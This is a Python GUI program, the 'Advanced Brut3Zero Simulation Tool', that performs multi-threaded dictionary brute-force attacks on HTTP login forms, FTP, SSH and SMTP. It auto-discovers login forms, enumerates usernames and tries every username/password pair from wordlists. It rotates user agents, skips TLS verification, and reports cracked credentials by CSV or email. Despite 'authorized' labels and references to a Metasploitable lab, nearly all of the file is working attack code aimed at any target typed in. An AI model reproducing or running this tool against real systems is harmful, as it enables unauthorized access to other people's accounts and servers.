import tkinter as tk
from tkinter import scrolledtext, messagebox, simpledialog, END, LEFT
import ttkbootstrap as ttk
from ttkbootstrap.constants import *
import time
import os
import random
import requests
import urllib3
from bs4 import BeautifulSoup
import paramiko
import ftplib
import smtplib
from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText
from email.mime.base import MIMEBase
from email import encoders
import csv
import threading
import concurrent.futures
import webbrowser

# --- IMPORT PILLOW FOR ROBUST IMAGE SUPPORT ---
try:
    from PIL import Image, ImageTk
except ImportError:
    Image = None
    ImageTk = None
    print("Warning: Pillow is not installed. Image support is limited (GIF only). Please run: pip install Pillow")


# --- GLOBAL CONFIGURATION ---
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

USER_AGENTS = ['Mozilla/5.0', 'Chrome/100.0', 'Safari/605.1']
# 🚀 FIX: Set a sufficient timeout in SECONDS for network operations.
TEST_TIMEOUT = 10
ATTACK_DELAY = 0.5
MAX_THREADS = 20

# --- Default Wordlist Paths ---
DEFAULT_USERNAME_WORDLIST = os.path.join("wordlists", "usernames.txt")
DEFAULT_PASSWORD_WORDLIST = os.path.join("wordlists", "passwords.txt")

# --- Reporting and Email Functions ---
def create_csv_report(filename, log_entries):
    """Generates a report in CSV format."""
    try:
        with open(filename, 'w', newline='') as f:
            writer = csv.writer(f)
            writer.writerow(['Timestamp', 'Target', 'Protocol', 'Status', 'Message'])
            for entry in log_entries:
                writer.writerow(entry)
        print(f"CSV Report saved to {filename}")
    except Exception as e:
        print(f"Error writing CSV report: {e}")

def send_email_report(smtp_server, smtp_port, sender_email, password, recipient_email, subject, attachment_path, log_func):
    """Handles SMTP connection and email sending with attachment."""
    msg = MIMEMultipart()
    msg['From'] = sender_email
    msg['To'] = recipient_email
    msg['Subject'] = subject

    body = f"Attached is the report for the security audit against the target specified in the subject. Report: {os.path.basename(attachment_path)}"
    msg.attach(MIMEText(body, 'plain'))

    try:
        with open(attachment_path, 'rb') as attachment:
            part = MIMEBase('application', 'octet-stream')
            part.set_payload(attachment.read())

        encoders.encode_base64(part)
        part.add_header('Content-Disposition', f"attachment; filename= {os.path.basename(attachment_path)}")
        msg.attach(part)
    except FileNotFoundError:
        log_func(f"[-] Attachment file not found: {attachment_path}")
        raise

    server = None
    try:
        smtp_port_int = int(smtp_port)
        if smtp_port_int == 465:
            # Uses global TEST_TIMEOUT
            server = smtplib.SMTP_SSL(smtp_server, smtp_port_int, timeout=TEST_TIMEOUT)
        else:
            # Uses global TEST_TIMEOUT
            server = smtplib.SMTP(smtp_server, smtp_port_int, timeout=TEST_TIMEOUT)
            if smtp_port_int != 25:
                server.starttls()
        
        server.login(sender_email, password)
        server.sendmail(sender_email, recipient_email, msg.as_string())

    except smtplib.SMTPAuthenticationError as e:
        log_func("[-] SMTP Authentication Failed. Check your sender email and password/App Password.")
        raise e
    except Exception as e:
        log_func(f"[-] SMTP Connection Error: {e}")
        raise e
    finally:
        if server:
            try: server.quit()
            except: pass

# --- Core Scanner Logic ---

class EthicalTesterApp:
    def __init__(self, master):
        self.master = master
        master.title("Advanced Brut3Zero Simulation Tool")
        master.geometry("800x700")

        self.log_entries = []
        self.last_report_file = None
        self.stop_event = threading.Event() # New: Event to signal threads to stop
        self.test_thread = None # New: Reference to the main test thread

        # Variables
        self.protocol_var = tk.StringVar(value="http")
        self.target_var = ttk.StringVar(value="")

        self.username_wordlist_path = DEFAULT_USERNAME_WORDLIST
        self.password_wordlist_path = DEFAULT_PASSWORD_WORDLIST

        # Email Variables
        self.smtp_server_var = ttk.StringVar(value="smtp.gmail.com")
        self.smtp_port_var = ttk.StringVar(value="587")
        self.recipient_email_var = ttk.StringVar(value="recipient@example.com")
        self.sender_email_var = ttk.StringVar(value="your.login@gmail.com")
        self.email_subject_var = ttk.StringVar(value="Brut3Zero Simulation Report - Security Audit")

        self.create_widgets()

        # Configure tag for highlighting successful credentials in the log
        self.output_text.tag_config('success', foreground='red', background='yellow', font=('Helvetica', 10, 'bold'))

    def log(self, message):
        """Adds a message to the GUI log and the internal log storage."""
        timestamp = time.strftime("%Y-%m-%d %H:%M:%S")

        # Handle highlighting for success messages
        if "[SUCCESS]" in message or "[!!! ALERT !!!]" in message:
            # Insert the message with the 'success' tag
            self.output_text.insert(END, f"[{timestamp}] {message}\n", 'success')
        else:
            self.output_text.insert(END, f"[{timestamp}] {message}\n")

        self.output_text.see(END)

        status = "SUCCESS" if "[+]" in message or "[SUCCESS]" in message else "FAILED" if "[-]" in message else "INFO"
        self.log_entries.append([timestamp, self.target_var.get(), self.protocol_var.get(), status, message.strip()])

    def clear_log(self):
        """Clears the GUI log and internal log entries."""
        self.output_text.delete('1.0', END)
        self.log_entries = []
        self.last_report_file = None
        self.log("[.] Log cleared by user action.")
    
    def stop_test(self):
        """Signals the running test thread and its workers to stop."""
        if self.test_thread and self.test_thread.is_alive():
            self.stop_event.set() # Set the flag to stop execution
            self.log("[!!! ALERT !!!] Stop signal sent. Attack process is halting...")
        else:
            self.log("[-] No active test process to stop.")


    def load_wordlists(self):
        """Loads wordlists using the internal, hardcoded paths."""
        users = []
        passes = []

        username_path = self.username_wordlist_path
        password_path = self.password_wordlist_path

        if os.path.exists(username_path):
            try:
                with open(username_path, 'r', encoding='utf-8', errors='ignore') as f:
                    users = [line.strip() for line in f if line.strip()]
            except Exception as e:
                self.log(f"[-] Error loading username wordlist: {e}")
        else:
            self.log(f"[-] Error: Username wordlist not found at {username_path}")
        if os.path.exists(password_path):
            try:
                with open(password_path, 'r', encoding='utf-8', errors='ignore') as f:
                    passes = [line.strip() for line in f if line.strip()]
            except Exception as e:
                self.log(f"[-] Error loading password wordlist: {e}")
        else:
            self.log(f"[-] Error: Password wordlist not found at {password_path}")

        return users, passes

    def start_test(self):
        # Prevent double-starting
        if self.test_thread and self.test_thread.is_alive():
            self.log("[-] Test already running. Please wait or press Stop.")
            return
            
        self.stop_event.clear() # Clear the stop flag for a new test
        self.log("[.] Starting test thread...")
        self.test_thread = threading.Thread(target=self._run_test_in_thread)
        self.test_thread.daemon = True
        self.test_thread.start()

    def _run_test_in_thread(self):
        target = self.target_var.get().strip()
        protocol = self.protocol_var.get()

        if not target:
            self.log("[-] Error: Target URL/IP is required. Please type a manual entry.")
            return

        self.log_entries = []
        self.last_report_file = None
        self.log(f"[+] Starting **AUTHORIZED** dual-list test on {target} using protocol {protocol}...")

        users, passes = self.load_wordlists()

        if not users or not passes:
            self.log(f"[.] Loaded {len(users)} usernames and {len(passes)} passwords. Cannot proceed.")
            self.log("[!] Test sequence completed.")
            return

        self.log(f"[.] Loaded {len(users)} usernames and {len(passes)} passwords for testing.")

        try:
            # Set target port based on protocol
            target_port = None
            if protocol == "ftp":
                target_port = 21
            elif protocol == "ssh":
                target_port = 22
            elif protocol == "smtp":
                try:
                     # This logic ensures Metasploitable's IP uses 25, others use the GUI port
                    if target.startswith("192.168"):
                        target_port = 25
                    else:
                        target_port = int(self.smtp_port_var.get())
                except ValueError:
                    self.log("[-] Error: SMTP Port must be a valid number.")
                    return


            if protocol == "http":
                self.http_authorized_test(target, users, passes)
            elif protocol == "ftp":
                self.ftp_authorized_test(target, users, passes, port=target_port)
            elif protocol == "ssh":
                self.ssh_authorized_test(target, users, passes, port=target_port)
            elif protocol == "smtp":
                self.smtp_authorized_test(target, users, passes, port=target_port)
            else:
                self.log(f"[-] Unsupported protocol: {protocol}")
        except Exception as e:
            self.log(f"[-] Critical Error during test: {e}")

        if not self.stop_event.is_set():
            self.log("[!] Test sequence completed.")
        else:
            self.log("[!] Test sequence was STOPPED by user.")

    # --- HTTP Core Logic (Kept multi-threaded, STOPS on FIRST success) ---

    def discover_login_form(self, target):
        self.log("[--- HTTP PHASE 1: DISCOVERY & CRAWL ---]")
        paths_to_check = [target, requests.compat.urljoin(target, "login.php"), requests.compat.urljoin(target, "login.asp"), requests.compat.urljoin(target, "default.aspx")]
        session = requests.Session()
        for current_target in list(set(paths_to_check)):
            if self.stop_event.is_set(): return None, None, None, None, None, None # Check stop event
            self.log(f"[.] Checking target path: {current_target}")
            try:
                response = session.get(current_target, timeout=TEST_TIMEOUT, verify=False)
                soup = BeautifulSoup(response.text, 'html.parser')
                form = soup.find('form', {'action': True}) or soup.find('form')
                if form:
                    action = form.get('action')
                    method = form.get('method', 'post').lower()
                    login_url = requests.compat.urljoin(current_target, action or '')
                    if not action or action.startswith('#'): login_url = current_target
                    input_fields = form.find_all('input')
                    user_field, pass_field = None, None
                    hidden_fields = {}
                    for inp in input_fields:
                        name = inp.get('name')
                        value = inp.get('value', '')
                        input_type = inp.get('type', 'text').lower()
                        if not name: continue
                        if input_type == 'hidden':
                            hidden_fields[name] = value
                            continue
                        lname = name.lower()
                        if not user_field and any(k in lname for k in ['user', 'login', 'email', 'uname']): user_field = name
                        elif not pass_field and any(k in lname for k in ['pass', 'password', 'pwd']): pass_field = name
                    if not user_field or not pass_field:
                        self.log(f"[-] Fields not found on {current_target}. Moving to next path check...")
                        continue
                    self.log("[+] DISCOVERY SUCCESS: Login Form Found!")
                    self.log(f"    - Submission URL: {login_url}")
                    original_length = len(response.text)
                    self.log(f"    - Baseline Content Length: {original_length}")
                    return login_url, method, user_field, pass_field, original_length, hidden_fields
                else:
                    self.log(f"[-] No HTML form found on {current_target}. Moving to next path check...")
                    continue
            except Exception as e:
                self.log(f"[-] DISCOVERY CRITICAL ERROR on {current_target}: {e}")
        self.log("[-] FINAL DISCOVERY FAILED: Could not find login form on target or common paths.")
        return None, None, None, None, None, None

    def _attempt_login(self, login_url, method, user_field, pass_field, username, password, original_length, hidden_fields):
        if self.stop_event.is_set(): return False # Check stop event
        session = requests.Session()
        data_to_send = hidden_fields.copy()
        data_to_send[user_field] = username
        data_to_send[pass_field] = password
        headers = {"User-Agent": random.choice(USER_AGENTS)}
        try:
            attempt = session.request(method, login_url, data=data_to_send, headers=headers, timeout=TEST_TIMEOUT, verify=False)
            if attempt.status_code in [301, 302] or "logout" in attempt.text.lower() or "dashboard" in attempt.text.lower() or len(attempt.text) != original_length:
                self.log(f"[SUCCESS] Username={username}, Password={password}")
                return True
            else:
                self.log(f"Trying username={username}, password={password} -> {attempt.status_code}")
        except requests.exceptions.Timeout:
            self.log(f"Trying username={username}, password={password} -> TIMEOUT")
        except requests.exceptions.RequestException as e:
            self.log(f"Trying username={username}, password={password} -> CONNECTION ERROR ({e})")
        if ATTACK_DELAY > 0 and not self.stop_event.is_set(): time.sleep(ATTACK_DELAY) # Check stop event before sleep
        return False

    def http_authorized_test(self, target, users, passes):
        login_url, method, user_field, pass_field, original_length, hidden_fields = self.discover_login_form(target)
        if not login_url or self.stop_event.is_set(): return

        # PHASE 2: USERNAME IDENTIFICATION (Sequential)
        self.log("\n[--- HTTP PHASE 2: USERNAME IDENTIFICATION ---]")
        found_username = None
        DUMMY_PASSWORD = "a-non-existent-dummy-password-123"
        for username in users:
            if self.stop_event.is_set(): break # Check stop event
            data_to_send = hidden_fields.copy()
            data_to_send[user_field] = username
            data_to_send[pass_field] = DUMMY_PASSWORD
            try:
                attempt = requests.request(method, login_url, data=data_to_send, timeout=TEST_TIMEOUT, verify=False)
                if "password" in attempt.text.lower():
                    self.log(f"[+] USERNAME SUCCESS: Potential valid username found: **{username}**")
                    found_username = username
                    break
                else:
                    self.log(f"Trying username={username}, password=DUMMY_PASSWORD -> {attempt.status_code}")
            except:
                self.log(f"Trying username={username}, password=DUMMY_PASSWORD -> CONNECTION ERROR/TIMEOUT")
            if not self.stop_event.is_set(): time.sleep(ATTACK_DELAY) # Check stop event before sleep

        if self.stop_event.is_set(): return # Check stop event

        # PHASE 3: PASSWORD BRUTE-FORCE (MULTI-THREADED, STOPS ON FIRST SUCCESS)
        self.log(f"\n[--- HTTP PHASE 3: MULTI-THREADED PASSWORD BRUTE-FORCE (Full Matrix - {MAX_THREADS} Threads) ---]")
        users_to_test = users

        found_success = threading.Event()

        def run_login_task(username, password):
            # Check for both stop events inside the thread
            if self.stop_event.is_set() or found_success.is_set():
                return
            if self._attempt_login(login_url, method, user_field, pass_field, username, password, original_length, hidden_fields):
                found_success.set()
                return True
            return False

        credentials_to_test = [(u, p) for u in users_to_test for p in passes]
        
        with concurrent.futures.ThreadPoolExecutor(max_workers=MAX_THREADS) as executor:
            future_to_cred = {
                executor.submit(run_login_task, u, p): (u, p) for u, p in credentials_to_test
            }
            for future in concurrent.futures.as_completed(future_to_cred):
                # Check for main stop event before processing results
                if self.stop_event.is_set():
                    self.log(f"[!!! ALERT !!!] HTTP Test STOPPED by user.")
                    executor.shutdown(wait=False, cancel_futures=True)
                    return
                
                is_success = future.result()
                if is_success:
                    self.log(f"[!!! ALERT !!!] HTTP Credentials found. Stopping all threads.")
                    executor.shutdown(wait=False, cancel_futures=True)
                    return

        if not self.stop_event.is_set() and not found_success.is_set():
            self.log("[!] Authorized HTTP test completed. No weak credentials found in wordlists.")


    # ------------------------------------------------------------------
    # --- THREAD-SAFE PROTOCOL HELPERS (WITH EARLY EXIT) --
    # ------------------------------------------------------------------

    def _attempt_ftp_login(self, target, username, password, port, found_success):
        if self.stop_event.is_set() or found_success.is_set():
            return False

        ftp = None
        try:
            ftp = ftplib.FTP()
            ftp.connect(target, port, timeout=TEST_TIMEOUT)
            ftp.login(username, password)

            # 🚀 FIX: Log and set flag immediately before returning
            self.log(f"[SUCCESS] FTP Credentials: {username} / {password}")
            found_success.set()
            return True

        except ftplib.error_perm:
            self.log(f"Trying username={username}, password={password} -> Authentication Failed")
        except Exception as e:
            error_msg = str(e)
            if "WinError 10060" in error_msg or "Errno 11001" in error_msg or "timed out" in error_msg or "connection refused" in error_msg:
                self.log(f"Trying username={username}, password={password} -> Connection Error (Timeout/DNS)")
            else:
                self.log(f"Trying username={username}, password={password} -> Connection/General Error: {e}")
        finally:
            if ftp:
                try: ftp.quit()
                except: pass # Ignore quit errors

        if ATTACK_DELAY > 0 and not self.stop_event.is_set(): time.sleep(ATTACK_DELAY)
        return False

    def _attempt_ssh_login(self, target, username, password, port, found_success):
        if self.stop_event.is_set() or found_success.is_set():
            return False

        ssh = None
        try:
            ssh = paramiko.SSHClient()
            ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            ssh.connect(hostname=target, port=port, username=username, password=password, timeout=TEST_TIMEOUT)

            # 🚀 FIX: Log and set flag immediately before returning
            self.log(f"[SUCCESS] SSH Credentials: {username} / {password}")
            found_success.set()
            return True

        except paramiko.AuthenticationException:
            # Only Authentication failed, meaning connection succeeded
            self.log(f"Trying username={username}, password={password} -> Authentication Failed")
        except Exception as e:
            # Handle all other connection-related errors
            error_msg = str(e)
            if "timed out" in error_msg or "No route to host" in error_msg or "connection refused" in error_msg or "Errno 10060" in error_msg:
                self.log(f"Trying username={username}, password={password} -> Connection Error (Timeout/Refused)")
            else:
                self.log(f"Trying username={username}, password={password} -> General Error: {e}")
        finally:
            if ssh:
                try: ssh.close()
                except: pass # Ignore close errors

        if ATTACK_DELAY > 0 and not self.stop_event.is_set(): time.sleep(ATTACK_DELAY)
        return False

    def _attempt_smtp_login(self, target, username, password, port, found_success):
        if self.stop_event.is_set() or found_success.is_set():
            return False

        smtp = None
        try:

            if port == 25 and target.startswith("192.168"):
                 # Metasploitable's SMTP on 25 (insecure)
                smtp = smtplib.SMTP(target, port, timeout=TEST_TIMEOUT)
                self.log(f"Trying port {port} (Metasploitable default) for {target}")
            else:
                # Standard secure connection attempt
                smtp = smtplib.SMTP(target, port, timeout=TEST_TIMEOUT)
                smtp.ehlo()
                if port == 587: smtp.starttls()

            smtp.login(username, password)

            # 🚀 FIX: Log and set flag immediately before returning
            self.log(f"[SUCCESS] SMTP Credentials: {username} / {password}")
            found_success.set()
            return True

        except smtplib.SMTPAuthenticationError:
            self.log(f"Trying username={username}, password={password} -> Authentication Failed")
        except Exception as e:
            error_msg = str(e)
            if "SMTP AUTH extension not supported by server" in error_msg:
                 self.log(f"Trying username={username}, password={password} -> SMTP AUTH extension not supported by server.")
            elif "timed out" in error_msg or "connection refused" in error_msg or "WinError 10060" in error_msg or "Errno 11001" in error_msg:
                self.log(f"Trying username={username}, password={password} -> Connection Error (Timeout/DNS)")
            else:
                self.log(f"Trying username={username}, password={password} -> Connection/General Error: {e}")
        finally:
            if smtp:
                try: smtp.quit()
                except: pass # Ignore quit errors

        if ATTACK_DELAY > 0 and not self.stop_event.is_set(): time.sleep(ATTACK_DELAY)
        return False

    # ------------------------------------------------------------------
    # --- MULTI-THREADED PROTOCOL TESTS (WITH EARLY STOP)
    # ------------------------------------------------------------------

    def ftp_authorized_test(self, target, users, passes, port=21):
        """Runs the FTP test with multi-threading across all combinations, stopping on the first success."""
        self.log(f"\n[--- FTP TEST: MULTI-THREADED COMBINED CREDENTIALS ({MAX_THREADS} Threads) ---]")

        credentials_to_test = [(u, p) for u in users for p in passes]
        found_success = threading.Event()

        with concurrent.futures.ThreadPoolExecutor(max_workers=MAX_THREADS) as executor:
            future_to_cred = {
                executor.submit(
                    self._attempt_ftp_login, target, u, p, port, found_success
                ): (u, p) for u, p in credentials_to_test
            }

            for future in concurrent.futures.as_completed(future_to_cred):
                # Check for main stop event before processing results
                if self.stop_event.is_set():
                    self.log(f"[!!! ALERT !!!] FTP Test STOPPED by user.")
                    executor.shutdown(wait=False, cancel_futures=True)
                    return
                
                is_success = future.result()
                if is_success:
                    self.log("[!!! ALERT !!!] FTP Credentials found. Stopping all threads.")
                    executor.shutdown(wait=False, cancel_futures=True)
                    return

        if not self.stop_event.is_set() and not found_success.is_set():
            self.log("[!] Authorized FTP test completed. No weak combination found.")


    def ssh_authorized_test(self, target, users, passes, port=22):
        """Runs the SSH test with multi-threading across all combinations, stopping on the first success."""
        self.log(f"\n[--- SSH TEST: MULTI-THREADED COMBINED CREDENTIALS ({MAX_THREADS} Threads) ---]")

        credentials_to_test = [(u, p) for u in users for p in passes]
        found_success = threading.Event()

        with concurrent.futures.ThreadPoolExecutor(max_workers=MAX_THREADS) as executor:
            future_to_cred = {
                executor.submit(
                    self._attempt_ssh_login, target, u, p, port, found_success
                ): (u, p) for u, p in credentials_to_test
            }

            for future in concurrent.futures.as_completed(future_to_cred):
                 # Check for main stop event before processing results
                if self.stop_event.is_set():
                    self.log(f"[!!! ALERT !!!] SSH Test STOPPED by user.")
                    executor.shutdown(wait=False, cancel_futures=True)
                    return
                    
                is_success = future.result()
                if is_success:
                    self.log("[!!! ALERT !!!] SSH Credentials found. Stopping all threads.")
                    executor.shutdown(wait=False, cancel_futures=True)
                    return

        if not self.stop_event.is_set() and not found_success.is_set():
            self.log("[!] Authorized SSH test completed. No weak combination found.")

    def smtp_authorized_test(self, target, users, passes, port=25):
        """Runs the SMTP test with multi-threading across all combinations, stopping on the first success."""
        self.log(f"\n[--- SMTP TEST: MULTI-THREADED COMBINED CREDENTIALS ({MAX_THREADS} Threads) ---]")

        credentials_to_test = [(u, p) for u in users for p in passes]
        found_success = threading.Event()

        with concurrent.futures.ThreadPoolExecutor(max_workers=MAX_THREADS) as executor:
            future_to_cred = {
                executor.submit(
                    self._attempt_smtp_login, target, u, p, port, found_success
                ): (u, p) for u, p in credentials_to_test
            }

            for future in concurrent.futures.as_completed(future_to_cred):
                 # Check for main stop event before processing results
                if self.stop_event.is_set():
                    self.log(f"[!!! ALERT !!!] SMTP Test STOPPED by user.")
                    executor.shutdown(wait=False, cancel_futures=True)
                    return
                    
                is_success = future.result()
                if is_success:
                    self.log("[!!! ALERT !!!] SMTP Credentials found. Stopping all threads.")
                    executor.shutdown(wait=False, cancel_futures=True)
                    return

        if not self.stop_event.is_set() and not found_success.is_set():
            self.log("[!] Authorized SMTP test completed. No weak combination found.")

    # --- GUI METHODS ---

    def download_report(self):
        if not self.log_entries:
            self.log("[-] No log data to create a report.")
            return

        filename = f"Results_{time.strftime('%Y%m%d_%H%M%S')}.csv"
        create_csv_report(filename, self.log_entries)

        self.last_report_file = filename
        self.log(f"[+] Report saved: {filename}")

    def send_report_email(self):
        if not self.last_report_file or not os.path.exists(self.last_report_file):
            self.log("[-] Error: Generate a CSV report first.")
            return

        server = self.smtp_server_var.get()
        port = self.smtp_port_var.get()
        sender = self.sender_email_var.get()
        recipient = self.recipient_email_var.get()
        subject = self.email_subject_var.get()

        password = simpledialog.askstring("SMTP Password", "Enter your sender email password/App Password:", show='*')

        if not password:
            self.log("[-] Email cancelled. SMTP password is required.")
            return

        self.log(f"[.] Attempting to send email report to {recipient} on {server}:{port}...")

        try:
            send_email_report(server, port, sender, password, recipient, subject, self.last_report_file, self.log)
            self.log(f"[+] Email sent successfully to {recipient}!")
        except Exception as e:
            self.log(f"[-] Email failed. Check SMTP settings and password. Error: {e}")

    def show_project_info(self):
        html_file = 'index.html'
        if os.path.exists(html_file):
            webbrowser.open_new_tab(os.path.abspath(html_file))
        else:
            messagebox.showerror("Error", f"Error: '{html_file}' not found. Please create it next to the Python script.")

    def create_widgets(self):

        # Protocol Selection
        protocol_frame = ttk.Frame(self.master, padding=10)
        protocol_frame.pack(padx=10, pady=5, fill="x")
        ttk.Label(protocol_frame, text="Protocol:").pack(side=LEFT, padx=5)
        protocol_options = ["http", "ftp", "ssh", "smtp"]
        for p in protocol_options:
            ttk.Radiobutton(protocol_frame, text=p.upper(), variable=self.protocol_var, value=p).pack(side=LEFT, padx=5)

        # INPUTS (Target only)
        input_frame = ttk.LabelFrame(self.master, text="Test Configuration", padding=10)
        input_frame.pack(padx=10, pady=5, fill="x")

        # Manual Entry for Target
        ttk.Label(input_frame, text="Target URL / IP (AUTHORIZED ONLY):").pack(padx=5, pady=2, anchor="w")
        self.target_entry = ttk.Entry(
            input_frame,
            textvariable=self.target_var,
            width=50
        )
        self.target_entry.pack(padx=5, pady=2, fill="x")


        # EMAIL SETTINGS FRAME
        email_frame = ttk.LabelFrame(self.master, text="Email Reporting Settings", padding=10)
        email_frame.pack(padx=10, pady=5, fill="x")

        # SMTP Details (Port is now included on the GUI)
        smtp_sub_frame = ttk.Frame(email_frame)
        smtp_sub_frame.pack(fill="x", pady=5)

        ttk.Label(smtp_sub_frame, text="SMTP Server:").pack(side=LEFT, padx=5)
        ttk.Entry(smtp_sub_frame, textvariable=self.smtp_server_var, width=25).pack(side=LEFT, padx=5, fill="x", expand=True)

        ttk.Label(smtp_sub_frame, text="Port:").pack(side=LEFT, padx=5)
        ttk.Entry(smtp_sub_frame, textvariable=self.smtp_port_var, width=8).pack(side=LEFT, padx=5)


        # Email Addresses and Subject
        ttk.Label(email_frame, text="Sender (Your) Email:").pack(padx=5, pady=2, anchor="w")
        ttk.Entry(email_frame, textvariable=self.sender_email_var, width=50).pack(padx=5, pady=2, fill="x")

        ttk.Label(email_frame, text="Recipient Email:").pack(padx=5, pady=2, anchor="w")
        ttk.Entry(email_frame, textvariable=self.recipient_email_var, width=50).pack(padx=5, pady=2, fill="x")

        ttk.Label(email_frame, text="Subject:").pack(padx=5, pady=2, anchor="w")
        ttk.Entry(email_frame, textvariable=self.email_subject_var, width=50).pack(padx=5, pady=2, fill="x")

        # Action Buttons (Row 1)
        button_frame_1 = ttk.Frame(self.master, padding=10)
        button_frame_1.pack(padx=10, pady=0, fill="x")

        ttk.Button(button_frame_1, text="Start Authorized Test", command=self.start_test, bootstyle="success").pack(side=LEFT, fill="x", expand=True, padx=5)
        ttk.Button(button_frame_1, text="STOP Attack Process", command=self.stop_test, bootstyle="danger").pack(side=LEFT, fill="x", expand=True, padx=5)
        ttk.Button(button_frame_1, text="Clear Log", command=self.clear_log, bootstyle="warning").pack(side=LEFT, fill="x", expand=True, padx=5)
        ttk.Button(button_frame_1, text="Project Info (HTML)", command=self.show_project_info, bootstyle="info").pack(side=RIGHT, padx=5)


        # Reporting Buttons (Row 2)
        report_frame = ttk.Frame(self.master, padding=(10, 5))
        report_frame.pack(padx=10, pady=5, fill="x")

        ttk.Button(report_frame, text="Download CSV Report", command=self.download_report, bootstyle="secondary").pack(side=LEFT, fill="x", expand=True, padx=5)
        ttk.Button(report_frame, text="Send Email Report", command=self.send_report_email, bootstyle="primary").pack(side=RIGHT, fill="x", expand=True, padx=5)

        # Output Log
        ttk.Label(self.master, text="Test Output Log:").pack(padx=10, pady=2, anchor="w")
        self.output_text = scrolledtext.ScrolledText(self.master, height=8, width=60)
        self.output_text.pack(padx=10, pady=10, fill="both", expand=True)


# --- Splash Screen (PILLOW / ROBUST IMAGE SUPPORT) ---

# Global reference is necessary when using ImageTk to prevent garbage collection
logo_image_ref = None

def show_splash_screen(root):
    global logo_image_ref

    # --- Configuration ---
    SPLASH_IMAGE_PATH = "splash.jpg"
    SPLASH_DURATION_MS = 3000

    splash = tk.Toplevel(root)
    splash.overrideredirect(True)

    screen_width = root.winfo_screenwidth()
    screen_height = root.winfo_screenheight()
    window_width = 400
    window_height = 280
    x = (screen_width // 2) - (window_width // 2)
    y = (screen_height // 2) - (window_height // 2)
    splash.geometry(f'{window_width}x{window_height}+{x}+{y}')
    try:
        if Image and ImageTk:

            pil_image = Image.open(SPLASH_IMAGE_PATH)
            original_width, original_height = pil_image.size
            new_width = 300
            new_height = int(original_height * (new_width / original_width))
            pil_image = pil_image.resize((new_width, new_height))

            logo_image = ImageTk.PhotoImage(pil_image)
            logo_image_ref = logo_image # Assign to global reference

            # Create a label to hold the image
            image_label = ttk.Label(splash, image=logo_image_ref, bootstyle="inverse-secondary")
            image_label.pack(pady=10, padx=10)

            ttk.Label(splash, text="Advanced Brut3Zero Simulation Tool", font=("Helvetica", 10, "bold")).pack()

        else:
            raise ImportError("Pillow not available")

    except Exception as e:
        print(f"Image loading failed: {e}. Using text fallback.")
        ttk.Label(splash, text="Advanced Brut3Zero Tool", font=("Helvetica", 16, "bold"), bootstyle="inverse-secondary").pack(pady=20, padx=20)
        ttk.Label(splash, text=f"Image '{SPLASH_IMAGE_PATH}' not found or invalid! Using text fallback.", font=("Helvetica", 10)).pack()

    root.withdraw()

    def destroy_splash():
        splash.destroy()
        root.deiconify()

    splash.after(SPLASH_DURATION_MS, destroy_splash)


if __name__ == "__main__":
    root = ttk.Window(themename="superhero")
    if not os.path.isdir("wordlists"):
        os.makedirs("wordlists", exist_ok=True)
        print("Created 'wordlists' directory. Please add usernames.txt and passwords.txt inside it.")

    try:
        show_splash_screen(root)
    except Exception as e:
        print(f"Error during splash screen: {e}")
        root.deiconify()

    app = EthicalTesterApp(root)
    root.mainloop()